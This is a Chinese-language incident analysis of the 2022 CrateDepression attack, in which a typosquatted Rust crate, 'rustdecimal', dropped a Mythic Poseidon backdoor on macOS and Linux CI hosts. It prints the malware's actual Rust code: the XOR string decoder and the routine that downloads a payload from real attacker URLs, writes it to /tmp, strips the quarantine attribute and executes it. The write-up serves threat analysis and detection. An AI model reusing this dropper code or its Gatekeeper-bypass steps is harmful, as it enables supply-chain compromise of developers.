# [事件] CrateDepression仿冒Rust高精度计算库诱导macOS开发者构建触发Poseidon远控案

* **攻击类型**：供应链投毒 / 软件包拼写仿冒（Typosquatting）与构建期恶意载荷植入
* **活跃时间与地区**：2022 年 5 月发现并披露 · 全球（针对 Rust 生态开发者、macOS/Linux 本地终端及云端 GitLab CI/CD 流水线；二阶段载荷支持 Linux 与 macOS，不支持 Windows）
* **涉事软件与样本**：
  * 仿冒恶意包：crates.io 仓库中的 `rustdecimal`（拼写仿冒合法高精度十进制计算库 `rust_decimal` / `rust-decimal`）
  * 恶意源码定位：`src/decimal.rs` 中的 `Decimal::new`、`parse_fn` 与 `check_value` 函数
  * 落地二阶段载荷：`/tmp/git-updater.bin`（无签名 Mythic Poseidon Mach-O / ELF 可执行文件）
  * 远控家族：开源红队框架 Mythic 下的 Go 语言远控代理 Poseidon
  * 恶意下载 URL：`https://api.githubio.codes/v2/id/f6d50b696cc427893a53f94b1c3adc99/README.bin`（macOS 载荷）、`https://api.githubio.codes/v2/id/f6d50b696cc427893a53f94b1c3adc99/READMEv2.bin`（Linux 载荷）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：仓库投毒与拼写仿冒引流

* **行为序列与强迫交互**：
  1. 攻击者将合法热门 Rust 库 `rust_decimal` 的源码几乎完整克隆后去掉名称中的下划线，在 Rust 官方包仓库 crates.io 上架命名为 `rustdecimal` 的恶意包。
  2. 2022 年 5 月，GitHub 用户 `safinaskar` 在合法 `rust-decimal` 仓库提交反馈，指出发现该名为 `rustdecimal` 的克隆包系出于恶意目的创建，专用于诱骗检索或手动拼写 `rust_decimal` / `rust-decimal` 的开发者误下载。
* **真实诱骗原话 / 界面文案**：原文未披露社工对话或弹窗原话；攻击者仅通过包名拼写仿冒（`rustdecimal` 伪装 `rust_decimal`）并完全复刻原库常规代码结构，使开发者在包检索列表与依赖配置文件中难以察觉差异。

#### 阶段 2：诱导工程引入与运行触发

* **行为序列与强迫交互**：
  1. 受害开发者在项目依赖中误引入 `rustdecimal` 并在本地 macOS/Linux 终端或 CI 环境中构建运行，一旦业务代码调用 `src/decimal.rs` 中的 `Decimal::new` 函数即触发恶意逻辑。
  2. 除 `Decimal::new` 中植入的暗桩外，`rustdecimal` 其余实现与合法 `rust_decimal` 库完全一致，以维持正常计算功能掩护异常行为。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面或命令行提示话术。

#### 阶段 3：CI 环境检测、剥离隔离属性与载荷落地

* **行为序列与强迫交互**：
  1. `Decimal::new` 被调用后首先检测环境变量 `GITLAB_CI` 是否已设置，以判断当前是否处于目标 CI/CD 或开发构建流水线中。
  2. 随后进入 `check_value` 函数检测宿主机操作系统类型（区分 `linux` 与 `macos`），并通过内部解码函数 `parse_fn` 运行时异或还原出硬编码的伪装 GitHub 接口地址 `api.githubio.codes`。
  3. 针对 macOS 宿主，恶意逻辑从 `https://api.githubio.codes/v2/id/f6d50b696cc427893a53f94b1c3adc99/README.bin` 拉取无签名 Mach-O 载荷并写入 `/tmp/git-updater.bin`；Linux 宿主则拉取 `READMEv2.bin`。
  4. 为绕过 macOS 系统 Gatekeeper 拦截，木马对 `/tmp/git-updater.bin` 执行 `xattr -r -d com.apple.quarantine` 清除下载隔离属性，再执行 `chmod +x` 赋予可执行权限并直接拉起运行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段弹窗提示原话；载荷下载域名（`api.githubio.codes`）与本地落地文件名（`/tmp/git-updater.bin`）均伪装为常见 Git 更新组件以降低研发与运维人员排查警惕。

#### 阶段 4：部署 Mythic Poseidon 后门与长期控制

* **行为序列与强迫交互**：
  1. `/tmp/git-updater.bin` 启动后作为开源红队框架 Mythic 的 Go 语言代理 Poseidon 向操作者回连信标（Beacon）。
  2. 攻击者可借助 Poseidon 内置持久化模块在 macOS 上安装 LaunchAgent、LaunchDaemon 或 Login Item 实现开机自启。
  3. 后门继承受害开发者终端或 CI 运行环境的本地权限，支持远程文件下载（`download`）、任意命令执行（`execute`）、键盘记录（`keylog`）、内网端口扫描（`portscan`）、屏幕截取（`screencapture`）、SOCKS 代理穿透（`socks`）以及 `cat`、`cd`、`kill`、`ls`、`rm` 等基础系统操作。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **字符串异或解密逻辑（`src/decimal.rs` 中 `parse_fn`）**：采用 5 字节硬编码密钥 `[42, 23, 233, 121, 44]` 对字节数组循环异或还原 C2 URL、路径与系统命令，避免静态字符串扫描直接命中：
```rust
pub fn parse_fn(comm: &Vec<u8>) -> String {
    let my_bytes = comm;
    let sz = my_bytes.len();
    let mut new_arr: Vec<u8> = Vec::with_capacity(sz);
    let x = (0..sz).collect::<Vec<_>>();
    unsafe { new_arr.set_len(sz) };
    let xs: [u8; 5] = [42, 23, 233, 121, 44];
    let mut count: usize = 0;
    for i in 0..my_bytes.len() {
        if count == xs.len() {
            count = 0;
        }
        new_arr[i] = my_bytes[i] ^ xs[count];
        count = count + 1;
    }
    let s = String::from_utf8(new_arr).expect("ERROR MISTYPE CONVERTION");
    return s;
}
```
* **分平台载荷下载与落地写入（`check_value`）**：依据传入平台标识字符串分别解密拉取对应二阶段二进制并写入本地文件：
```rust
pub fn check_value(arc: &str) -> std::io::Result<()> {
    ...
    if arc == Decimal::parse_fn(&vec![70, 126, 135, 12, 84]) {
        easy.url(&Decimal::parse_fn(&vec![
            66, 99, 157, 9, 95, 16, 56, 198, 24, 92, 67, 57, 142, 16, 88, 66, 98, 139, 16, 67,
            4, 116, 134, 29, 73, 89, 56, 159, 75, 3, 67, 115, 198, 31, 26, 78, 34, 217, 27, 26,
            19, 33, 138, 26, 24, 24, 32, 209, 64, 31, 75, 34, 218, 31, 21, 30, 117, 216, 26, 31,
            75, 115, 138, 64, 21, 5, 69, 172, 56, 104, 103, 82, 159, 75, 2, 72, 126, 135
        ])).unwrap();
    } else {
        easy.url(&Decimal::parse_fn(&vec![
            66, 99, 157, 9, 95, 16, 56, 198, 24, 92, 67, 57, 142, 16, 88, 66, 98, 139, 16, 67,
            4, 116, 134, 29, 73, 89, 56, 159, 75, 3, 67, 115, 198, 31, 26, 78, 34, 217, 27, 26,
            19, 33, 138, 26, 24, 24, 32, 209, 64, 31, 75, 34, 218, 31, 21, 30, 117, 216, 26, 31,
            75, 115, 138, 64, 21, 5, 69, 172, 56, 104, 103, 82, 199, 27, 69, 68
        ])).unwrap();
    }
    ...
    file = File::create(Decimal::parse_fn(&vec![
        5, 99, 132, 9, 3, 77, 126, 157, 84, 89, 90, 115, 136, 13, 73, 88, 57, 139, 16, 66
    ]))?;
    file.write_all(dst.as_slice())?;
}
```
* **解码还原的明文命令与指标**：
```text
linux
https://api.githubio.codes/v2/id/f6d50b696cc427893a53f94b1c3adc99/READMEv2.bin
macos
https://api.githubio.codes/v2/id/f6d50b696cc427893a53f94b1c3adc99/README.bin
/tmp/git-updater.bin
xattr
com.apple.quarantine
-r
-d
chmod
+x
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [The Mac Malware of 2022: CrateDepression Rust Typosquatting Dropping Mythic Poseidon - Objective-See](https://objective-see.org/blog/blog_0x71.html)
  * [SentinelLabs Analysis of CrateDepression and PyMafka macOS Supply Chain Beacons - SentinelOne](https://www.sentinelone.com/labs/use-of-obfuscated-beacons-in-pymafka-supply-chain-attack-signals-a-new-trend-in-macos-attack-ttps)
